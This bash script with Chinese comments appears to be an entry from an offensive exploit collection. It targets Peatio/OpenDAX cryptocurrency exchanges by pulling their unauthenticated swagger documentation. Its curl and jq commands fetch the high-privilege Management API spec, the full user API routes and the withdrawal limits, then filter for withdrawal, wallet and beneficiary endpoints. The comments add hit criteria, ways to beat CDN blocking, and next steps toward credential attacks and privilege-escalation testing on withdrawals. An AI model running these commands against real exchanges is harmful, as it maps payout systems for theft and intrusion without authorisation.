#!/usr/bin/env bash
# Peatio（Peatio/OpenDAX 系交易所撮合引擎）swagger 文档端点未授权读取
# 原理：Peatio 的 grape-swagger 文档路由与 public/* 信息端点默认不挂鉴权中间件，
#       零凭据即可拉取全量接口清单。其中 Management API swagger 自述为
#       "server-to-server API with high privileges"，含创建/查询/process/cancel 提现、
#       账户余额、币种、受益人、钱包等接口的完整路径与参数；用户 API swagger 则给出
#       全部 330 条路由的请求参数定义。两者直接支撑出款链路还原与后续凭证/签名攻击。
# 前置：目标部署 Peatio API（常见前缀 /api/v2/peatio）；无需账号/Cookie/任何请求头。
# 关联：同栈 Barong 服务的同型问题见 barong-swagger-doc-unauth-and-version-leak（id 723），
#       OpenDAX 栈各服务（peatio/barong）文档端点鉴权策略需逐个验证，不能以一处推断另一处。

HOST="api.<target-domain>"

# ① 高权限判据：Management API swagger（server-to-server 高权限接口文档匿名可读即中）
curl -sS -A "Mozilla/5.0" "https://$HOST/api/v2/peatio/management/swagger" -o mgmt_swagger.json
jq -r '.info, (.paths|keys|length)' mgmt_swagger.json
# 命中判据：info.title == "Peatio Management API v2"、description 含
#   "Management API is server-to-server API with high privileges."、paths 非空
#   实测样本：HTTP 200、88298 字节、45 条服务端高权限路由
# 提取出款链路相关端点：
jq -r '.paths|keys[]' mgmt_swagger.json | sort | grep -Ei 'withdraw|beneficiary|wallet|balance|currency'

# ② 用户 API 全量路由与参数（含提现/受益人/限额的完整 schema）
curl -sS -A "Mozilla/5.0" "https://$HOST/api/v2/peatio/swagger" -o swagger.json
jq -r '.info, .basePath, (.paths|keys|length)' swagger.json
# 命中判据：info.title 形如 "<产品> User API v2"、swagger "2.0"、basePath "/api/v2"、paths 数量大
#   实测样本：HTTP 200、394027 字节、330 条路径、version 2.6.0，
#   含 /api/v2/account/withdraws、/api/v2/management/withdraws/new 等全部参数定义

# ③ 提现限额与 KYC 等级映射（复用价值：直接拿到限额↔KYC 等级结构，用于额度规划与风控阈值评估）
curl -sS -A "Mozilla/5.0" "https://$HOST/api/v2/peatio/public/withdraw_limits?limit=100"
# 命中判据：JSON 数组，元素形如
#   {"id":13,"group":"any","kyc_level":"5","limit_24_hour":"5.0","limit_1_month":"150.0"}

# 失败常见原因：
# - 404 / HTML 回落：部署前缀不同（网关可能改写前缀）。对候选前缀逐一探测
#   /api/v2/peatio/swagger，返回 200 且 JSON 含 info.title 即定位正确前缀。
# - 401/403：运维给文档端点挂了鉴权（并非所有实例默认开放）。management/swagger、
#   /swagger、/public/withdraw_limits 三处鉴权策略不一定一致，逐个试，别一处 401 就放弃。
# - 空响应/超时：CDN（本目标前置 Cloudflare，直连可读）拦默认 UA 时，
#   补 -A "Mozilla/5.0 ... Chrome/130" 再试。

# 后续动作提示（文档泄露之后的利用不在本条目范围）：
# - Management 路由按文档要求用管理密钥签名/JWT 鉴权 → 需先拿到凭证才可调用；
# - swagger.json 里的参数定义可直接用于构造用户侧提现请求做越权/限额测试。